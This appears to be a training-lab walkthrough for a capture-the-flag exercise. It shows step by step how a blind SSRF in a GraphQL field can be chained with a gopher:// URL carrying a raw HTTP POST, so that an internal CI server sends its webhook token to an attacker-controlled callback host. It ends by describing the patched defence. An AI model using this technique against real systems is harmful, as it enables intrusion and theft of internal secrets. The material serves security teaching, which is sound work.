# GQL-INS-02 · The CI hook

## Goal

Read the release vault passphrase that NexaLink's build-server connection returns, which needs the token the internal
CI server signs its webhooks with.

## Steps

1. The beta GraphQL API at http://127.0.0.1:9080/graphql/beta is enabled for Bluefin Analytics only. Sign in as
   `priya.nair` (password `NexaLink!2026`) and create an API key on **Settings → API keys**; send it as
   `Authorization: Bearer YOUR-API-KEY`.
2. Introspection is off, but field suggestions are on. A query for a field that does not exist, such as
   `{ previewSource(url: "x") { ok } }`, answers *Did you mean "previewSyncSource"?*, and
   `mutation { connectCI(token: "x") { connected } }` answers *Did you mean "connectCi"?*.
3. `query($u: String!) { previewSyncSource(url: $u) { ok } }` with a partner CSV
   (`http://files.partnerdrive.example/files/contacts.csv`) answers `{"ok": true}` and nothing else: the preview is
   blind, and you never see what it read.
4. The internal CI server, http://ci.nexalink.internal:8080/ (the build server NexaLink connects to), has
   `POST /api/hooks/test`, which sends a test webhook, with header `X-CI-Token`, to a partner address on port 80 or
   8080. Your callback listener (**Callbacks** on the academy, http://127.0.0.1:9090/callbacks) is such an address:
   any name under `cb.oast.test`, for example `http://t1a2b3c4d5.cb.oast.test/`.
5. libcurl also speaks gopher://, which sends the bytes after `/_` as they are. Write the whole HTTP request, set
   `Content-Length` to the exact length of the body and add `Connection: close`:

   ```text
   POST /api/hooks/test HTTP/1.1
   Host: ci.nexalink.internal:8080
   Content-Type: application/json
   Content-Length: 41
   Connection: close

   {"url":"http://t1a2b3c4d5.cb.oast.test/"}
   ```

   Percent-encode it (CR LF line ends included) after `gopher://ci.nexalink.internal:8080/_` and pass it as `url` to
   `previewSyncSource`. Count the body's length yourself: it changes with your label.
6. The callback listener shows the CI server's `POST` with `X-CI-Event: ping` and `X-CI-Token: …`.
7. `mutation($t: String!) { connectCi(token: $t) { connected integration releaseVaultPassphrase } }` with that token
   returns the release vault passphrase. The academy marks the lab solved when the passphrase appears in what
   connectCi returned, after your own previewSyncSource made the CI server send its test hook (a hook token
   obtained another way does not count).

`solution.py` in this folder does all of this.

## Why it works

The preview tells you only whether it worked, but libcurl runs with every protocol enabled. gopher:// lets a URL carry
a complete HTTP POST to an internal service, and the CI server's own side effect, a webhook to an address you control,
brings its token out where you can read it.

## In the patched build

previewSyncSource fetches with `safe_fetch`, which allows only http and https (R5) and refuses the CI server's
internal address (R2 to R4). The test hook is never triggered, and the academy records the attempt as *blocked*.
